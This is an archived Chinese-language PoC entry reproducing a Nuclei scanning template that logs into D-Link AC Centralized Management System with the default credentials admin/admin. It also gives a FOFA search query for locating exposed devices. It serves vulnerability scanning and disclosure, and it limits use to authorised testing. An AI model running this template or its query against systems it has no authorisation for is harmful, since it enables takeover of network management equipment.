---
title: 'dlink-centralized-default-login: D-Link AC Centralized Management System - Default Login'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link AC Centralized Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lkaxDni7BZ43S8s1gMkO9TaLXLO9E22i-6QuVF0AsGjhvkofzyF_2X7ZEpPM-b_PVzmCxQsX448LTtp7pG9nfq1JCfu226WHtk8U-Fp77ez7N78onF6f5yx8grJ6NDFD
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/D_Link_AC_Centralized_management_system__Default_weak_password.json
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
---

# dlink-centralized-default-login: D-Link AC Centralized Management System - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lkaxDni7BZ43S8s1gMkO9TaLXLO9E22i-6QuVF0AsGjhvkofzyF_2X7ZEpPM-b_PVzmCxQsX448LTtp7pG9nfq1JCfu226WHtk8U-Fp77ez7N78onF6f5yx8grJ6NDFD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link AC Centralized Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link AC Centralized Management System default login credentials were discovered.

## PoC

```yaml
id: dlink-centralized-default-login

info:
  name: D-Link AC Centralized Management System - Default Login
  author: SleepingBag945
  severity: high
  description: |
    D-Link AC Centralized Management System default login credentials were discovered.
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="AC集中管理平台" && body="D-Link路由器管理页"
  tags: default-login,dlink,vuln

http:
  - raw:
      - |
        POST /login.cgi  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && !contains(body_1,"flag=0")'
        condition: and

      - type: word
        part: header
        words:
          - "Set-Cookie"
          - "ac_userid"
        condition: and

      - type: word
        part: body
        words:
          - "window.open"
        condition: and
# digest: 490a0046304402207e4d0ab1678a91ef842f3187e4be481820a1d8aea15f9370aa42170e76d0669b02204a662f5f3256932f62b4b69c02e62d58621f9ea0e16494c7be3daa9e9b842d04:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-centralized-default-login-d-link-ac-centralized-management-system-default-login.yaml`](../../pocs/2025/2025_dlink-centralized-default-login-d-link-ac-centralized-management-system-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/d-link/dlink-centralized-default-login.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/D_Link_AC_Centralized_management_system__Default_weak_password.json
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/emadshanab/Goby_POC10/blob/main/README.md
